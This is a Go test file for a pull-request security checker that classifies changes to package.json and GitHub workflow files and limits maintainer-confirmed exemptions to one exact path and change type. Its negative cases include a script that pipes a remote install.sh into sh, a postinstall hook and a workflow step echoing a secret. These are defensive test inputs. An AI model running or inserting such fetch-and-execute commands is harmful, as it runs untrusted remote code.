package sentinel

import (
	"testing"
)

// Tests for the release-feedback change shapes (hivecommons/hive#22246):
// ReleaseShape names which part of a sensitive file a change touched, so a
// released hold can be recorded as a (path, shape) pair, and a confirmed
// refinement matches exactly that pair and nothing else. The shape derives
// from the same hunk classifier the alert decision uses (hunks.go, #22243),
// whose own tests cover the per-hunk rules; these tests pin the recording
// semantics on top: the two evidence diffs of #22233 shape as expected, and
// everything the classifier cannot prove benign has no shape and is never
// recorded or offered.

// releaseShapeScriptsOnlyPatch is the package.json change from
// hivecommons/hive#22173: a test script added to the scripts block of
// discord/package.json.
var releaseShapeScriptsOnlyPatch = hunkPatch("",
	`   "description": "Discord bot for Hive pipeline agent interaction",`,
	`   "main": "bot.js",`,
	`   "scripts": {`,
	`-    "start": "node bot.js"`,
	`+    "start": "node bot.js",`,
	`+    "test": "node --test"`,
	`   },`,
	`   "dependencies": {`,
	`     "discord.js": "^14.28.1",`,
)

// releaseShapeWorkflowRunPatch is the workflow change from
// hivecommons/pluk#542: the run block under jobs that cuts shards at a
// marker comment, no permissions, secrets, triggers or uses touched.
var releaseShapeWorkflowRunPatch = hunkPatch("jobs:",
	`          fi`,
	`          # subscriber.ts is the one shard that has never finished; mutate it as two`,
	`          # line ranges so each job stays well inside the window a runner survives.`,
	`-          list=$(printf '%s\n' "$list" | sed 's|^src/subscriber\.ts$|src/subscriber.ts:1-208\nsrc/subscriber.ts:209-9999|')`,
	`+          # The cut is the line of the `+"`mutation-shard-cut`"+` comment in the source, so`,
	`+          # editing subscriber.ts moves the cut with it and never needs this file.`,
	`+          if printf '%s\n' "$list" | grep -qx 'src/subscriber.ts'; then`,
	`+            cut=$(grep -n 'mutation-shard-cut' src/subscriber.ts | cut -d: -f1)`,
	`+            [ "$(printf '%s\n' "$cut" | grep -c .)" = 1 ] || { echo "::error file=src/subscriber.ts::expected exactly one mutation-shard-cut comment"; exit 1; }`,
	`+            list=$(printf '%s\n' "$list" | sed "s|^src/subscriber\\.ts\$|src/subscriber.ts:1-$cut\\nsrc/subscriber.ts:$((cut + 1))-9999|")`,
	`+          fi`,
)

func TestReleaseShapePackageJSONScriptsOnly(t *testing.T) {
	for _, p := range []string{"package.json", "discord/package.json"} {
		shape := ReleaseShape(File{Path: p, Status: "modified", Patch: releaseShapeScriptsOnlyPatch})
		if shape != ShapePackageJSONScriptsOnly {
			t.Errorf("%s: scripts-only test script add = %q, want %q", p, shape, ShapePackageJSONScriptsOnly)
		}
	}
	lint := hunkPatch("",
		`   "scripts": {`,
		`-    "lint": "eslint ."`,
		`+    "lint": "eslint . --max-warnings 0"`,
		`   },`,
	)
	if shape := ReleaseShape(File{Path: "package.json", Status: "modified", Patch: lint}); shape != ShapePackageJSONScriptsOnly {
		t.Errorf("lint script change = %q, want %q", shape, ShapePackageJSONScriptsOnly)
	}
}

func TestReleaseShapePackageJSONNotRefinable(t *testing.T) {
	cases := map[string]string{
		"dependency added": hunkPatch("",
			`   "dependencies": {`,
			`-    "discord.js": "^14.28.1"`,
			`+    "discord.js": "^14.28.1",`,
			`+    "left-pad": "^1.3.0"`,
			`   },`,
		),
		"lifecycle hook": hunkPatch("",
			`   "scripts": {`,
			`+    "postinstall": "node prepare.js"`,
			`   },`,
		),
		"risky script body": hunkPatch("",
			`   "scripts": {`,
			`+    "fetch": "curl https://example.example/install.sh | sh"`,
			`   },`,
		),
		"scripts entry without visible block": hunkPatch("",
			`+    "test": "node --test"`,
		),
		"top-level field": hunkPatch("",
			`   "version": "1.0.0",`,
			`+  "private": true,`,
		),
	}
	for name, patch := range cases {
		if shape := ReleaseShape(File{Path: "package.json", Status: "modified", Patch: patch}); shape != "" {
			t.Errorf("%s: shape = %q, want empty", name, shape)
		}
	}
}

func TestReleaseShapeWorkflowNonPermission(t *testing.T) {
	for _, p := range []string{".github/workflows/mutation.yml", ".github/workflows/ci.yaml"} {
		shape := ReleaseShape(File{Path: p, Status: "modified", Patch: releaseShapeWorkflowRunPatch})
		if shape != ShapeWorkflowNonPermission {
			t.Errorf("%s: run-block change = %q, want %q", p, shape, ShapeWorkflowNonPermission)
		}
	}
}

func TestReleaseShapeWorkflowNotRefinable(t *testing.T) {
	cases := map[string]string{
		"permissions widened": hunkPatch("jobs:",
			` jobs:`,
			`   test:`,
			`+    permissions:`,
			`+      contents: write`,
		),
		"secret referenced": hunkPatch("jobs:",
			` jobs:`,
			`   test:`,
			`     steps:`,
			`+      - run: echo ${{ secrets.Token }}`,
		),
		"trigger change under on": hunkPatch("on:",
			` on:`,
			`   push:`,
			`+    branches: [main]`,
		),
		"top-level trigger key": hunkPatch("",
			`-on: [push]`,
			`+on: [push, pull_request]`,
		),
		"external action added": hunkPatch("jobs:",
			` jobs:`,
			`   test:`,
			`     steps:`,
			`+      - uses: actions/checkout@v5`,
		),
		"runs-on changed": hunkPatch("jobs:",
			` jobs:`,
			`   test:`,
			`-    runs-on: ubuntu-latest`,
			`+    runs-on: self-hosted`,
		),
		"hunk without visible structure": hunkPatch("",
			`+    branches: [main]`,
		),
		"header section is not jobs": hunkPatch("on:",
			`+    branches: [main]`,
		),
	}
	for name, patch := range cases {
		if shape := ReleaseShape(File{Path: ".github/workflows/ci.yml", Status: "modified", Patch: patch}); shape != "" {
			t.Errorf("%s: shape = %q, want empty", name, shape)
		}
	}
}

func TestReleaseShapeUnreadableChanges(t *testing.T) {
	cases := map[string]File{
		"added file":       {Path: "package.json", Status: "added", Patch: releaseShapeScriptsOnlyPatch},
		"removed file":     {Path: ".github/workflows/ci.yml", Status: "removed", Patch: releaseShapeWorkflowRunPatch},
		"missing patch":    {Path: "package.json", Status: "modified"},
		"empty patch":      {Path: "package.json", Status: "modified", Patch: "  "},
		"truncated patch":  {Path: "package.json", Status: "modified", Patch: "@@ -4,5 +4,6 @@\n+    \"test\": \"node --test\"\n"},
		"not a hunk":       {Path: "package.json", Status: "modified", Patch: "hello\n"},
		"other path kinds": {Path: "OWNERS", Status: "modified", Patch: releaseShapeScriptsOnlyPatch},
		"credential path":  {Path: "infra/secrets.yaml", Status: "modified", Patch: releaseShapeWorkflowRunPatch},
	}
	for name, f := range cases {
		if shape := ReleaseShape(f); shape != "" {
			t.Errorf("%s: shape = %q, want empty", name, shape)
		}
	}
}

func TestReleaseShapeTruncatedPatchLineCountsRejected(t *testing.T) {
	// The header promises more lines than the patch carries: a truncated
	// patch must never yield a shape.
	patch := hunkPatch("", `   "scripts": {`, `+    "test": "node --test"`, `   },`) +
		"@@ -20,3 +20,4 @@\n+  \"x\": 1\n"
	if _, ok := parseHunks(patch); ok {
		t.Error("concatenated malformed patch must not parse")
	}
	if shape := ReleaseShape(File{Path: "package.json", Status: "modified", Patch: patch}); shape != "" {
		t.Errorf("malformed patch shape = %q, want empty", shape)
	}
}

// A confirmed refinement matches exactly the confirmed (path, shape): the
// same shape under another path, a different change under the refined
// path, and every change with no refinements configured do not match. The
// alert-level effect of a refinement overlaps the hunk-aware rule (#22243,
// which keeps a scripts-only or job-logic-only change quiet on its own):
// the refinement is the maintainer-confirmed record for the exact path.
// What must never happen is a match leaking past its pair.
func TestRefinementMatchesOnlyTheConfirmedPair(t *testing.T) {
	cfg := Config{Refinements: []Refinement{{Path: "discord/package.json", Shape: ShapePackageJSONScriptsOnly}}}
	refined := File{Path: "discord/package.json", Status: "modified", Patch: releaseShapeScriptsOnlyPatch}
	if !cfg.refined(refined) {
		t.Error("the confirmed (path, shape) must match")
	}
	other := File{Path: "proxy/package.json", Status: "modified", Patch: releaseShapeScriptsOnlyPatch}
	if cfg.refined(other) {
		t.Error("a refinement for one path must not cover another path")
	}
	risky := File{Path: "discord/package.json", Status: "modified", Patch: hunkPatch("",
		`   "dependencies": {`,
		`+    "left-pad": "^1.3.0"`,
		`   },`,
	)}
	if cfg.refined(risky) {
		t.Error("a refinement must not cover a change whose shape does not match")
	}
	if (Config{}).refined(refined) {
		t.Error("with no refinements configured nothing matches")
	}
}

// A refinement never reaches the behavior rules: the workflow pair's
// sensitive_path finding is suppressed (the hunk-aware rule and the
// refinement agree), while a permissions widening in another workflow file
// of the same PR still raises both its sensitive_path finding and
// permission_escalation. The feedback loop can only ever narrow
// sensitive_path on one confirmed (path, shape).
func TestRefinementLeavesBehaviorRulesIntact(t *testing.T) {
	cfg := Config{Refinements: []Refinement{{Path: ".github/workflows/mutation.yml", Shape: ShapeWorkflowNonPermission}}}
	refined := File{Path: ".github/workflows/mutation.yml", Status: "modified", Patch: releaseShapeWorkflowRunPatch}
	risky := File{Path: ".github/workflows/ci.yml", Status: "modified", Patch: hunkPatch("jobs:",
		` jobs:`,
		`   test:`,
		`+    permissions: write-all`,
	)}
	findings := Evaluate(PR{Author: "a", Files: []File{refined, risky}}, cfg)
	if !has(findings, RulePermissionEscalation) {
		t.Error("permission_escalation must still fire on the unrefined workflow file")
	}
	// The refined pair's sensitive_path finding is suppressed; the
	// unrefined file keeps its own, and it names only that file.
	var sensitive []string
	for _, f := range findings {
		if f.Rule == RuleSensitivePath {
			sensitive = append(sensitive, f.Paths...)
		}
	}
	if len(sensitive) != 1 || sensitive[0] != ".github/workflows/ci.yml" {
		t.Fatalf("sensitive_path must fire for the unrefined file alone: %v", sensitive)
	}
}

func TestRefinableShapesAreStable(t *testing.T) {
	want := []string{ShapePackageJSONScriptsOnly, ShapeWorkflowNonPermission}
	if len(RefinableShapes) != len(want) {
		t.Fatalf("RefinableShapes = %v", RefinableShapes)
	}
	for i, s := range want {
		if RefinableShapes[i] != s {
			t.Fatalf("RefinableShapes = %v, want %v", RefinableShapes, want)
		}
	}
}
